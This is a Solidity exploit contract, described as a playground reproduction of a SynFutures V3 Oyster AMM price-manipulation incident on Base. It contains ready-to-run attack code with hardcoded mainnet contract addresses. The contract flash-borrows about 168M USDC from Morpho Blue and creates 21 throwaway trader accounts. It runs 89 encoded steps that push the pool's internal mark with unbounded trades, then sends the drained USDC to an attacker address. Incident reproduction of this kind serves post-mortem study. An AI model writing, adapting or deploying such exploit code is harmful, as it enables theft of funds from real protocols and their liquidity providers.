// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-21 SynFutures V3 (Oyster AMM) incident on Base.
// Same calls as the Foundry suite, with no cheats: a no-fee Morpho Blue flash loan supplies the
// ~168.38M USDC working capital, so the contract starts empty and the USDC left after the loan is
// pulled back is the profit.
//
// SynFutures V3 settles perpetual positions against the pool's OWN internal AMM mark with no TWAP
// and no price bound. Every trade() in the attack opens both execution guards: the price-limit tick
// is the extreme +/-300000 (no price bound) and the 16-bit stability-fee-ratio guard is 0xffff (no
// fee bound). With the guards open the attacker flash-borrows USDC, seeds liquidity, pushes the mark
// up with large longs at tick +300000, and across 18 identical unprivileged accounts opens the same
// 236.957437e18 base position on a 25,000 USDC margin and unwinds it with the mirror short at tick
// -300000. Each account settles out at ~46,190 USDC against the moved mark. The self-funded trade
// burst moves the mark and the settlement pays out on the moved mark.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IInstrument {
    function trade(bytes32[2] calldata args) external;
    function add(bytes32[2] calldata args) external;
    function place(bytes32[2] calldata args) external;
}

interface IGate {
    function deposit(bytes32 arg) external;
    function withdraw(bytes32 arg) external;
}

// One disposable trader account. The pool keys positions per caller, so the attack spreads the
// identical 236.957437e18 position across 21 of these to mirror the on-chain accounts.
contract Trader {
    address internal immutable boss;

    constructor() {
        boss = msg.sender;
    }

    modifier onlyBoss() {
        require(msg.sender == boss, "not boss");
        _;
    }

    function approveMax(IERC20 token, address spender) external onlyBoss {
        token.approve(spender, type(uint256).max);
    }

    function deposit(IGate gate, bytes32 w) external onlyBoss {
        gate.deposit(w);
    }

    function withdraw(IGate gate, bytes32 w) external onlyBoss {
        gate.withdraw(w);
    }

    function trade(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.trade(a);
    }

    function add(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.add(a);
    }

    function place(IInstrument pool, bytes32[2] calldata a) external onlyBoss {
        pool.place(a);
    }

    function sweep(IERC20 token) external onlyBoss {
        token.transfer(boss, token.balanceOf(address(this)));
    }
}

contract Exploit {
    uint256 constant NH = 21;
    uint256 constant NSTEP = 89;

    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IInstrument constant POOL = IInstrument(0x04d72Fb4803b4E02F14971e5bD092375Eb330749);
    IGate constant GATE = IGate(0x208B443983D8BcC8578e9D86Db23FbA547071270);

    uint256 constant FLASH = 168_377_478_000000; // 168,377,478 USDC, Morpho fee 0
    uint256 constant MASK128 = (1 << 128) - 1;

    uint32 constant EXPIRY = type(uint32).max; // 0xffffffff = the PERP (perpetual) instrument
    uint32 constant DEADLINE = 1_797_875_163; // unix deadline packed in every word
    uint16 constant TRADE_RATIO_GUARD = 0xffff; // trade opens the 16-bit stability-fee-ratio guard

    // op: 0 deposit, 1 withdraw, 2 trade, 3 add, 4 place.
    struct St {
        uint8 h;
        uint8 op;
        int256 tick;
        int256 size;
        uint256 amount;
        uint48 limitTicks;
        int256 tdu;
        int256 tdl;
    }

    Trader[NH] internal traders;

    // ---- Oyster AMM pack helpers (mirror github.com/SynFutures/oyster-sdk util.ts) ----

    function packTradeOrPlace(uint32 expiry, int24 tick, uint32 deadline, uint16 ratioGuard, uint256 amount, int256 size)
        internal
        pure
        returns (bytes32 w0, bytes32 w1)
    {
        uint256 p0 = (uint256(ratioGuard) << 88) | (uint256(deadline) << 56) | (uint256(uint24(tick)) << 32)
            | uint256(expiry);
        uint256 p1 = (uint256(uint128(int128(size))) << 128) | (amount & MASK128);
        w0 = bytes32(p0);
        w1 = bytes32(p1);
    }

    function packAdd(uint32 expiry, uint48 limitTicks, uint32 deadline, uint256 amount, int24 tdu, int24 tdl)
        internal
        pure
        returns (bytes32 w0, bytes32 w1)
    {
        uint256 p0 = (uint256(deadline) << 80) | (uint256(limitTicks) << 32) | uint256(expiry);
        uint256 p1 = (uint256(uint24(tdl)) << 152) | (uint256(uint24(tdu)) << 128) | (amount & MASK128);
        w0 = bytes32(p0);
        w1 = bytes32(p1);
    }

    function packGate(address token, uint256 quantity) internal pure returns (bytes32) {
        return bytes32((quantity << 160) | uint256(uint160(token)));
    }

    function buildWord(St memory s) internal pure returns (bytes32 w0, bytes32 w1) {
        if (s.op == 0 || s.op == 1) {
            w0 = packGate(address(USDC), s.amount);
            w1 = bytes32(0);
        } else if (s.op == 3) {
            (w0, w1) = packAdd(EXPIRY, s.limitTicks, DEADLINE, s.amount, int24(s.tdu), int24(s.tdl));
        } else {
            uint16 guard = s.op == 2 ? TRADE_RATIO_GUARD : 0;
            (w0, w1) = packTradeOrPlace(EXPIRY, int24(s.tick), DEADLINE, guard, s.amount, s.size);
        }
    }

    function run() external payable {
        MORPHO.flashLoan(address(USDC), FLASH, "");
        uint256 profit = USDC.balanceOf(address(this));
        USDC.transfer(ATTACKER, profit);
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "not morpho");

        uint256[NH] memory f = _fund();
        for (uint256 i = 0; i < NH; i++) {
            Trader t = new Trader();
            traders[i] = t;
            USDC.transfer(address(t), f[i]);
            t.approveMax(USDC, address(GATE));
        }

        St[NSTEP] memory s = _steps();
        for (uint256 i = 0; i < NSTEP; i++) {
            Trader t = traders[s[i].h];
            (bytes32 w0, bytes32 w1) = buildWord(s[i]);
            uint8 o = s[i].op;
            if (o == 0) t.deposit(GATE, w0);
            else if (o == 1) t.withdraw(GATE, w0);
            else if (o == 2) t.trade(POOL, [w0, w1]);
            else if (o == 3) t.add(POOL, [w0, w1]);
            else t.place(POOL, [w0, w1]);
        }

        for (uint256 i = 0; i < NH; i++) {
            traders[i].sweep(USDC);
        }

        USDC.approve(address(MORPHO), assets); // repay (fee 0)
    }

    function _fund() internal pure returns (uint256[NH] memory f) {
        f[0] = 35000000000;
        f[1] = 92535437000000;
        f[2] = 69782671362931;
        f[3] = 25000000000;
        f[4] = 25000000000;
        f[5] = 25000000000;
        f[6] = 25000000000;
        f[7] = 25000000000;
        f[8] = 25000000000;
        f[9] = 25000000000;
        f[10] = 25000000000;
        f[11] = 25000000000;
        f[12] = 25000000000;
        f[13] = 25000000000;
        f[14] = 25000000000;
        f[15] = 25000000000;
        f[16] = 25000000000;
        f[17] = 25000000000;
        f[18] = 25000000000;
        f[19] = 25000000000;
        f[20] = 25000000000;
    }

    function _steps() internal pure returns (St[NSTEP] memory s) {
        s[0]=St(0,0,0,0,35000000000,0,0,0);
        s[1]=St(1,0,0,0,92535437000000,0,0,0);
        s[2]=St(2,0,0,0,24315168000000,0,0,0);
        s[3]=St(3,0,0,0,25000000000,0,0,0);
        s[4]=St(4,0,0,0,25000000000,0,0,0);
        s[5]=St(5,0,0,0,25000000000,0,0,0);
        s[6]=St(6,0,0,0,25000000000,0,0,0);
        s[7]=St(7,0,0,0,25000000000,0,0,0);
        s[8]=St(8,0,0,0,25000000000,0,0,0);
        s[9]=St(9,0,0,0,25000000000,0,0,0);
        s[10]=St(10,0,0,0,25000000000,0,0,0);
        s[11]=St(11,0,0,0,25000000000,0,0,0);
        s[12]=St(12,0,0,0,25000000000,0,0,0);
        s[13]=St(13,0,0,0,25000000000,0,0,0);
        s[14]=St(14,0,0,0,25000000000,0,0,0);
        s[15]=St(15,0,0,0,25000000000,0,0,0);
        s[16]=St(16,0,0,0,25000000000,0,0,0);
        s[17]=St(17,0,0,0,25000000000,0,0,0);
        s[18]=St(18,0,0,0,25000000000,0,0,0);
        s[19]=St(19,0,0,0,25000000000,0,0,0);
        s[20]=St(20,0,0,0,25000000000,0,0,0);
        s[21]=St(0,2,-300000,-771611674630655733,35000000000000000000000,0,0,0);
        s[22]=St(0,2,-300000,-785180111083788623,0,0,0,0);
        s[23]=St(0,2,-300000,-450389077437529798,0,0,0,0);
        s[24]=St(0,2,-300000,-228024639717234116,0,0,0,0);
        s[25]=St(1,3,0,0,64218838000000000000000000,276441812210656,295,295);
        s[26]=St(1,2,300000,531368787149221883482946,28316599000000000000000000,0,0,0);
        s[27]=St(2,2,300000,456280832721004417401820,24315168000000000000000000,0,0,0);
        s[28]=St(3,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[29]=St(4,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[30]=St(5,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[31]=St(6,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[32]=St(7,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[33]=St(8,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[34]=St(9,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[35]=St(10,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[36]=St(11,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[37]=St(12,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[38]=St(13,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[39]=St(14,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[40]=St(15,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[41]=St(16,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[42]=St(17,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[43]=St(18,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[44]=St(19,2,300000,236957437282647221597,25000000000000000000000,0,0,0);
        s[45]=St(20,2,300000,236957437282647221608,25000000000000000000000,0,0,0);
        s[46]=St(0,2,73319,2013981604638900555,0,0,0,0);
        s[47]=St(2,0,0,0,45467503362931,0,0,0);
        s[48]=St(2,4,73305,991914853741313950873523,45467503362931000000000000,0,0,0);
        s[49]=St(1,2,-300000,-531368787149221883482946,0,0,0,0);
        s[50]=St(2,2,-300000,-456280832721004417401820,0,0,0,0);
        s[51]=St(3,2,-300000,-236957437282647221597,0,0,0,0);
        s[52]=St(4,2,-300000,-236957437282647221597,0,0,0,0);
        s[53]=St(5,2,-300000,-236957437282647221597,0,0,0,0);
        s[54]=St(6,2,-300000,-236957437282647221597,0,0,0,0);
        s[55]=St(7,2,-300000,-236957437282647221597,0,0,0,0);
        s[56]=St(8,2,-300000,-236957437282647221597,0,0,0,0);
        s[57]=St(9,2,-300000,-236957437282647221597,0,0,0,0);
        s[58]=St(10,2,-300000,-236957437282647221597,0,0,0,0);
        s[59]=St(11,2,-300000,-236957437282647221597,0,0,0,0);
        s[60]=St(12,2,-300000,-236957437282647221597,0,0,0,0);
        s[61]=St(13,2,-300000,-236957437282647221597,0,0,0,0);
        s[62]=St(14,2,-300000,-236957437282647221597,0,0,0,0);
        s[63]=St(15,2,-300000,-236957437282647221597,0,0,0,0);
        s[64]=St(16,2,-300000,-236957437282647221597,0,0,0,0);
        s[65]=St(17,2,-300000,-236957437282647221597,0,0,0,0);
        s[66]=St(18,2,-300000,-236957437282647221597,0,0,0,0);
        s[67]=St(19,2,-300000,-236957437282647221597,0,0,0,0);
        s[68]=St(20,2,-300000,-236957437282647221608,0,0,0,0);
        s[69]=St(1,1,0,0,92560436000000,0,0,0);
        s[70]=St(2,1,0,0,69712900084817,0,0,0);
        s[71]=St(3,1,0,0,46194599675,0,0,0);
        s[72]=St(4,1,0,0,46192109968,0,0,0);
        s[73]=St(5,1,0,0,46189620234,0,0,0);
        s[74]=St(6,1,0,0,46187130472,0,0,0);
        s[75]=St(7,1,0,0,46184640683,0,0,0);
        s[76]=St(8,1,0,0,46182150867,0,0,0);
        s[77]=St(9,1,0,0,46179661023,0,0,0);
        s[78]=St(10,1,0,0,46177171152,0,0,0);
        s[79]=St(11,1,0,0,46174681254,0,0,0);
        s[80]=St(12,1,0,0,46172191328,0,0,0);
        s[81]=St(13,1,0,0,46169701375,0,0,0);
        s[82]=St(14,1,0,0,46167211395,0,0,0);
        s[83]=St(15,1,0,0,46164721388,0,0,0);
        s[84]=St(16,1,0,0,46162231353,0,0,0);
        s[85]=St(17,1,0,0,46159741290,0,0,0);
        s[86]=St(18,1,0,0,46157251201,0,0,0);
        s[87]=St(19,1,0,0,46154761084,0,0,0);
        s[88]=St(20,1,0,0,46152270940,0,0,0);
    }
}
